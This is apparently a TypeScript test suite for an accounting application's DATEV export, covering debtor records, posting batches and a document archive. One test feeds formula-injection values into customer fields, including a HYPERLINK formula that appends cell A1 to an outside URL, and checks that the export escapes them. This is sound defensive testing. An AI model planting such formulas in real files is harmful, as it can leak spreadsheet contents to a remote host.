/** The files for DATEV beside the batch of postings: the customers as its debtors, and the documents for its archive. */
import { assert, layer } from "@effect/vitest";
import { Array, Effect, Option, Record, Schema, Stream, String, Struct } from "effect";
import { Zip } from "effect/encoding";

import * as Amount from "#domain/Amount";
import { CalendarDate } from "#domain/CalendarDate";
import type { CustomerId } from "#domain/Ids";
import { Phone } from "#domain/Phone";
import type { Settings } from "#domain/Settings";
import { CurrencyCode, Email } from "#domain/Text";
import * as Corrections from "#server/Corrections";
import { Writer } from "#server/database/Database";
import * as tables from "#server/database/schema/index";
import * as Datev from "#server/Datev";
import * as Erasure from "#server/Erasure";
import * as Invoices from "#server/Invoices";
import * as Ledger from "#server/Ledger";
import { inquiry, operation } from "#server/Operation";

import { addressIn } from "../support/places.ts";
import * as World from "../support/world.ts";

const january = { from: CalendarDate.make("2025-01-01"), until: CalendarDate.make("2025-01-31") };
const euro = CurrencyCode.make("EUR");

const shared: NonNullable<(typeof Settings.Encoded)["bookAccounts"]> = {
  receivable: "1400",
  credit: "1718",
  revenue: [],
  untaxed: "8200",
  reverseCharge: "8338",
  tax: "1776",
  money: {},
  elsewhere: "1000",
  noted: "1590",
  fees: "4970",
  grants: "4900",
  commission: "4760",
  commissionAbroad: "3123",
  inputTax: "1576",
  expenses: "4900",
};
const accounts = { ...shared, debtors: "10000" };
const datev = { consultant: 29_098, client: 55_003, yearBegins: 1 };

const work = (id: CustomerId) =>
  World.onAccount(
    id,
    Invoices.raise({
      lines: [
        { kind: "manual", description: "Work", amount: Amount.Amount.make(5000), taxable: false, taxClassId: null },
      ],
      due: World.begin,
    }),
  );

/** The rows of a file below its header, by the titles of its fields, without what is empty. */
const rowsOf = <E, R>(file: Effect.Effect<{ readonly content: Stream.Stream<Uint8Array, E> }, E, R>) =>
  inquiry(Effect.flatMap(file, ({ content }) => Stream.mkUint8Array(content))).pipe(
    Effect.map((bytes) => {
      const text = new TextDecoder("windows-1252", { ignoreBOM: true }).decode(bytes);
      const [header, titles = "", ...rows] = String.split(text, "\r\n");
      const named = String.split(titles, ";");
      return {
        header,
        fields: named.length,
        rows: Array.map(Array.filter(rows, String.isNonEmpty), (row) =>
          Record.filter(
            Record.fromEntries(Array.zip(named, String.split(row, ";"))),
            (field) => field !== "" && field !== '""',
          ),
        ),
      };
    }),
  );

/** The files in an archive, as whoever opens it finds them. */
const unpacked = <E>(content: Stream.Stream<Uint8Array, E>) =>
  content.pipe(
    Stream.pipeThroughChannel(Zip.decode()),
    Stream.mapEffect(({ body, header }) =>
      Effect.map(Stream.mkUint8Array(body), (bytes) => ({ name: header.path, text: new TextDecoder().decode(bytes) })),
    ),
    Stream.runCollect,
  );

const numbersIn = Schema.decodeEffect(World.Printed);

/** An archive that names a document as `document.xml` has it. */
const filed = (guid: string, name: string) =>
  `<document guid="${guid}" processID="2"><extension xsi:type="File" name="${name}"/><repository>` +
  '<level id="1" name="Buchführung"/><level id="2" name="IMPORT 2025 RA"/><level id="3" name="01 Januar"/>' +
  "</repository></document>";

layer(World.layer, { buildPerTest: true })("For DATEV", (test) => {
  test.effect(
    "customers are debtors with their names and addresses, and companies with their contact and tax number",
    () =>
      Effect.gen(function* () {
        yield* World.setRules({ bookAccounts: accounts, datev });
        yield* operation(
          Writer.use((writer) => writer.insert(tables.currencies).values({ code: euro, decimals: 2, rate: 1 })),
        );
        const person = yield* World.addCustomer("Jürgen Weiß", {
          currency: euro,
          language: "de",
          email: Email.make("weiss@example.com"),
          address: { ...addressIn("DE"), locality: "Köln", postcode: "50667", lines: ["Am Dom 1", "Hinterhaus"] },
        });
        const company = yield* World.addCustomer("Ada Lovelace", {
          currency: euro,
          company: "Analytical Engines",
          taxId: "EL 094259216",
          email: Email.make("ada@example.com"),
          address: { ...addressIn("NL"), postcode: "1012 JS", locality: "Amsterdam", lines: ["Dam 1"] },
        });
        const elsewhere = yield* World.addCustomer("Grace Hopper");
        const nowhere = yield* World.addCustomer("Nobody", { currency: euro });
        const erased = yield* World.addCustomer("Erased", { currency: euro });
        yield* Effect.forEach([person.id, company.id, elsewhere.id, erased.id], work);
        yield* World.onAccount(erased.id, Erasure.erase(true));

        const { fields, header, rows } = yield* rowsOf(Datev.debtors(january));
        assert.strictEqual(
          String.replace(/20250115\d{9}/, "…")(header),
          '"EXTF";700;16;"Debitoren/Kreditoren";5;…;;"";"";"";29098;55003;20250101;4;;;"";"";;;;"";;"";;;"";;;"";""',
        );
        assert.strictEqual(fields, 254);
        // Whoever owes in dollars is in no batch, and of whoever was erased nothing is known.
        assert.isTrue(nowhere.number > 0);
        assert.deepStrictEqual(rows, [
          {
            Konto: `${10_000 + person.number}`,
            "Name (Adressattyp keine Angabe)": '"Jürgen Weiß"',
            Adressattyp: '"0"',
            Kurzbezeichnung: '"Jürgen Weiß"',
            Straße: '"Am Dom 1"',
            Adresszusatz: '"Hinterhaus"',
            Postleitzahl: '"50667"',
            Ort: '"Köln"',
            Land: '"DE"',
            "E-Mail": '"weiss@example.com"',
            "Kunden-/Lief.-Nr.": `"${person.number}"`,
            Sprache: '"1"',
          },
          {
            Konto: `${10_000 + company.number}`,
            "Name (Adressattyp Unternehmen)": '"Analytical Engines"',
            Adressattyp: '"2"',
            Kurzbezeichnung: '"Analytical Engi"',
            "EU-Land": '"EL"',
            "EU-UStID": '"094259216"',
            Straße: '"Dam 1"',
            Ort: '"1012 JS Amsterdam"',
            Land: '"NL"',
            "E-Mail": '"ada@example.com"',
            "Kunden-/Lief.-Nr.": `"${company.number}"`,
            Sprache: '"5"',
            Ansprechpartner: '"Ada Lovelace"',
          },
        ]);

        yield* World.setRules({ bookAccounts: shared, datev });
        World.isWith(yield* Effect.flip(inquiry(Datev.debtors(january))), { rule: "debtors_not_set_up" });
      }),
  );

  test.effect("no text does anything in a spreadsheet, and none is longer for that than DATEV takes", () =>
    Effect.gen(function* () {
      yield* World.setRules({ bookAccounts: accounts, datev });
      yield* operation(
        Writer.use((writer) => writer.insert(tables.currencies).values({ code: euro, decimals: 2, rate: 1 })),
      );
      const { id } = yield* World.addCustomer('=HYPERLINK("https://example.com/?"&A1)', {
        currency: euro,
        company: `@SUM(${String.repeat(60)("1")})`,
        email: Email.make("=1+1@example.com"),
        phone: Phone.make("+4922112345678"),
        address: { ...addressIn("DE"), locality: "-Köln", postcode: "50667", lines: ["=Dom+1", "+2"] },
      });
      const invoice = yield* work(id);
      yield* World.onAccount(id, World.pay(invoice, "+49=1"));

      const debtors = yield* rowsOf(Datev.debtors(january));
      World.isWith(debtors.rows[0], {
        "Name (Adressattyp Unternehmen)": `"'@SUM(${String.repeat(44)("1")}"`,
        Kurzbezeichnung: `"'@SUM(111111111"`,
        Straße: `"'=Dom+1"`,
        Adresszusatz: `"'+2"`,
        Ort: `"'-Köln"`,
        Telefon: '"004922112345678"',
        "E-Mail": `"'=1+1@example.com"`,
        Ansprechpartner: `"'=HYPERLINK(""https://example.com/?""&A1)"`,
      });
      const batch = yield* rowsOf(Datev.batch(january));
      const paid = Array.map(batch.rows, (row) => row["Belegfeld 1"]);
      assert.deepStrictEqual(paid, ['"INV-1"', '"491"']);
      const fields = Array.flatMap([...debtors.rows, ...batch.rows], Record.values);
      assert.deepStrictEqual(
        Array.filter(fields, (field) => /^"?[-+=@]/u.test(field)),
        [],
      );
    }),
  );

  test.effect("documents are in an archive under the IDs by which the postings name them", () =>
    Effect.gen(function* () {
      yield* World.setRules({ bookAccounts: accounts, datev: { ...datev, documents: true } });
      yield* operation(
        Writer.use((writer) => writer.insert(tables.currencies).values({ code: euro, decimals: 2, rate: 1 })),
      );
      const { id } = yield* World.addCustomer("Ada Lovelace", { currency: euro });
      const invoice = yield* work(id);
      const note = yield* World.onAccount(
        id,
        Effect.flatMap(Ledger.invoiceOf(invoice.id), (found) =>
          Corrections.creditAmount(found, Amount.Amount.make(400), "Goodwill"),
        ),
      );
      const later = { from: CalendarDate.make("2025-02-01"), until: CalendarDate.make("2025-02-28") };
      World.isWith(yield* Effect.flip(inquiry(Datev.documents(later))), { _tag: "NotFound" });
      const archive = yield* inquiry(Datev.documents(january));
      assert.strictEqual(archive.name, "DATEV_Belege_20250101_20250131.zip");
      const [list, ...documents] = yield* unpacked(archive.content);
      assert(list !== undefined);
      assert.strictEqual(list.name, "document.xml");
      assert.include(list.text, `<content>${filed(invoice.id, "INV-1.pdf")}${filed(note, "CN-1.pdf")}</content>`);
      assert.deepStrictEqual(
        yield* Effect.forEach(documents, ({ name, text }) =>
          Effect.map(numbersIn(text), ({ sheets }) => [name, ...Array.map(sheets, Struct.get("number"))]),
        ),
        [
          ["INV-1.pdf", "INV-1"],
          ["CN-1.pdf", "CN-1"],
        ],
      );

      const { rows } = yield* rowsOf(Datev.batch(january));
      assert.deepStrictEqual(
        Array.map(rows, (row) => [row["Belegfeld 1"], row["Beleglink"]]),
        [
          ['"INV-1"', `"BEDI ""${invoice.id}"""`],
          ['"CN-1"', `"BEDI ""${note}"""`],
        ],
      );
      yield* World.setRules({ bookAccounts: accounts, datev });
      const plain = yield* rowsOf(Datev.batch(january));
      assert.isTrue(Array.every(plain.rows, (row) => Option.isNone(Record.get(row, "Beleglink"))));
    }),
  );
});
